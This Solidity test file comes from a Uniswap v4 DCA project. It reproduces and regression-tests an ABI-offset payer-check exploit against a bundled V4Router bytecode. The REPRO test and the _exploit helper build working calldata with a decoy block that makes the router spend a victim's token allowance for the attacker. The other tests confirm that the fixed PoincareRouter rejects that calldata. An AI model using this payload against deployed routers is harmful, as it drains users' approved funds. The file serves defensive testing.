// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {BaseCustomAccounting} from "@openzeppelin/uniswap-hooks/src/base/BaseCustomAccounting.sol";
import {PoincareDCA} from "../../src/periphery/PoincareDCA.sol";
import {PoincareRouter} from "../../src/periphery/PoincareRouter.sol";
import {AttackBase} from "./AttackBase.sol";

/// @title R6: the router PoincareDCA trades through (lib/hookmate V4Router bytecode) and the
///        March 2026 "Router04" ABI-offset payer exploit class.
/// @notice lib/hookmate/src/artifacts/V4Router.sol ships the router as init code only. Its
///         runtime dispatches `swap(bytes,uint256)` (0xaf2b4aba) and checks the payer with
///         `CALLER == calldataload(0xa4)`: a FIXED calldata offset (164), while `data` itself is
///         decoded through the ABI offset word at 0x04. These tests run that local bytecode.
///
///         Fix (F-2): the app, SDK and DCA move to `src/periphery/PoincareRouter.sol`, which has
///         no `swap(bytes,uint256)`, no payer argument and no assembly; the payer is msg.sender.
///         The REPRO below keeps documenting the hookmate bytecode; `test_R6_fix_*` run the same
///         attack against PoincareRouter (full coverage in test/periphery/PoincareRouter.t.sol).
contract R6RouterTest is AttackBase {
    address victim = makeAddr("victim");

    // BaseData {amount, amountLimit, payer, receiver, flags} (z0r0z v4-router layout)
    uint256 constant SINGLE_SWAP = 1;

    function setUp() public {
        _baseSetUp();
        _deploy(prodConfig(), 3_000_000e18, 1_000e18, 0x9006);
        _t0().mint(victim, 1_000_000e18);
        // the victim keeps an ERC-20 allowance on the router (as a direct-swap UI leaves it
        // after a failed or partial swap, or an infinite approval)
        vm.prank(victim);
        _t0().approve(address(swapRouter), type(uint256).max);
    }

    function _data(uint256 amount, address payer, address receiver) internal view returns (bytes memory) {
        // exact-input (negative amount in the BaseData convention is not used here: amount is
        // the input; flags select single-pool exact-in)
        return abi.encode(amount, uint256(0), payer, receiver, SINGLE_SWAP, true, key, bytes(""));
    }

    function _call(bytes memory data) internal {
        (bool ok, bytes memory ret) = address(swapRouter).call(abi.encodeWithSelector(bytes4(0xaf2b4aba), data, DEADLINE));
        if (!ok) {
            assembly { revert(add(ret, 32), mload(ret)) }
        }
    }

    /// @dev Layout check: a canonical call by the payer itself works.
    function test_R6_canonicalCallByPayerWorks() public {
        uint256 b = _t1().balanceOf(victim);
        vm.prank(victim);
        _call(_data(1_000e18, victim, victim));
        assertGt(_t1().balanceOf(victim), b, "canonical swap paid out");
    }

    /// @dev Canonical call naming someone else as payer is refused (the fixed-offset check).
    function test_R6_canonicalCallNamingVictimIsRefused() public {
        vm.prank(attacker);
        vm.expectRevert();
        _call(_data(1_000e18, victim, attacker));
    }

    /// @dev The Router04 exploit class: a non-canonical ABI offset. Word 0x04 points past a
    ///      decoy block whose third word (calldata 0xa4) is the attacker; the real `data` names
    ///      the victim as payer. Kept as a REPRO: it passes when the local router is exploitable.
    function test_REPRO_R6_nonCanonicalOffsetSpendsVictimAllowance() public {
        bytes memory real = _data(10_000e18, victim, attacker);
        // decoy: 5 words placed where a canonical encoding would put BaseData
        // layout: [sel][off][deadline][decoy0..decoy4][len][real...]
        bytes memory cd = abi.encodePacked(
            bytes4(0xaf2b4aba),
            uint256(0x40 + 5 * 32), // offset of `data` (relative to args start)
            DEADLINE,
            uint256(0), // 0x44: canonical length slot (decoy)
            uint256(0), // 0x64
            uint256(0), // 0x84
            uint256(uint160(attacker)), // 0xa4: the word the payer check reads
            uint256(0), // 0xc4
            uint256(real.length),
            real
        );
        uint256 v0 = _t0().balanceOf(victim);
        uint256 a1 = _t1().balanceOf(attacker);
        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(swapRouter).call(cd);
        emit log_named_uint("call succeeded (1=yes)", ok ? 1 : 0);
        if (!ok) emit log_bytes(ret);
        assertTrue(ok, "non-canonical call refused");
        emit log_named_decimal_uint("victim token0 spent", v0 - _t0().balanceOf(victim), 18);
        emit log_named_decimal_uint("attacker token1 gained", _t1().balanceOf(attacker) - a1, 18);
        assertEq(v0 - _t0().balanceOf(victim), 10_000e18, "victim paid");
        assertGt(_t1().balanceOf(attacker), a1, "attacker received");
    }

    /// @dev PoincareDCA itself never leaves an allowance on the router: after every fill path
    ///      (fill, a fill that reverts on minOut) its allowance is 0, so the DCA's escrow is not
    ///      exposed to this class even while the router is vulnerable.
    function test_R6_dcaLeavesNoRouterAllowance() public {
        PoincareDCA.OrderParams memory p;
        p.zeroForOne = true;
        p.amountIn = 100_000e18;
        p.slices = 10;
        p.interval = 3600;
        p.deadline = uint64(block.timestamp + 9 * 3600 + 1800);
        p.maxSpreadBps = 10_000;
        p.maxSlippageBps = 100;
        vm.prank(user);
        uint256 id = dca.createOrder(p);
        vm.prank(keeper);
        dca.executeSlice(id);
        assertEq(_t0().allowance(address(dca), address(swapRouter)), 0);
        assertEq(_t1().allowance(address(dca), address(swapRouter)), 0);

        // the escrow (90,000 token0) cannot be pulled through the offset trick
        bytes memory real = _data(1e18, address(dca), attacker);
        bytes memory cd = abi.encodePacked(
            bytes4(0xaf2b4aba), uint256(0x40 + 5 * 32), DEADLINE, uint256(0), uint256(0), uint256(0),
            uint256(uint160(attacker)), uint256(0), uint256(real.length), real
        );
        vm.prank(attacker);
        (bool ok,) = address(swapRouter).call(cd);
        assertFalse(ok, "DCA escrow pulled");
        assertEq(_t0().balanceOf(address(dca)), 90_000e18 + 10e18, "escrow and the 0.10% fee of one slice");
    }

    // ------------------------------------------------------------------ F-2 fix: PoincareRouter

    /// @dev The exploit payload of the REPRO, sent to `target`; returns what the victim lost.
    function _exploit(address target) internal returns (uint256 victimLoss, bool ok) {
        bytes memory real = _data(10_000e18, victim, attacker);
        bytes memory cd = abi.encodePacked(
            bytes4(0xaf2b4aba), uint256(0x40 + 5 * 32), DEADLINE, uint256(0), uint256(0), uint256(0),
            uint256(uint160(attacker)), uint256(0), uint256(real.length), real
        );
        uint256 v0 = _t0().balanceOf(victim);
        vm.prank(attacker);
        (ok,) = target.call(cd);
        victimLoss = v0 - _t0().balanceOf(victim);
    }

    /// @dev Same victim (unlimited allowance on each router), same attacker, same payload: the
    ///      hookmate router loses the victim 10,000 token0; PoincareRouter refuses the call.
    function test_R6_fix_poincareRouterRefusesExploit() public {
        PoincareRouter pr = new PoincareRouter(poolManager);
        vm.prank(victim);
        _t0().approve(address(pr), type(uint256).max);

        uint256 snap = vm.snapshotState();
        (uint256 lossOld, bool okOld) = _exploit(address(swapRouter));
        assertTrue(okOld);
        assertEq(lossOld, 10_000e18, "hookmate router: victim drained (the REPRO)");
        vm.revertToState(snap);

        (uint256 lossNew, bool okNew) = _exploit(address(pr));
        assertFalse(okNew, "PoincareRouter accepted the exploit calldata");
        assertEq(lossNew, 0, "PoincareRouter: victim untouched");
        assertEq(_t0().allowance(victim, address(pr)), type(uint256).max, "allowance untouched");
    }

    /// @dev On PoincareRouter the only way to move the victim's allowance is to be the victim:
    ///      the attacker's own canonical call (naming the victim nowhere it could matter) pays
    ///      from the attacker, and without an allowance of its own it reverts.
    function test_R6_fix_poincareRouterPayerIsMsgSender() public {
        PoincareRouter pr = new PoincareRouter(poolManager);
        vm.prank(victim);
        _t0().approve(address(pr), type(uint256).max);
        uint256 v0 = _t0().balanceOf(victim);
        vm.prank(attacker);
        vm.expectRevert(); // attacker has no allowance on pr: transferFrom(attacker) fails
        pr.swapExactTokensForTokens(10_000e18, 0, true, key, abi.encode(victim), attacker, DEADLINE);
        assertEq(_t0().balanceOf(victim), v0);

        // the victim's own call works and pays from the victim
        uint256 b = _t1().balanceOf(victim);
        vm.prank(victim);
        pr.swapExactTokensForTokens(1_000e18, 1, true, key, "", victim, DEADLINE);
        assertEq(v0 - _t0().balanceOf(victim), 1_000e18);
        assertGt(_t1().balanceOf(victim), b);
    }
}
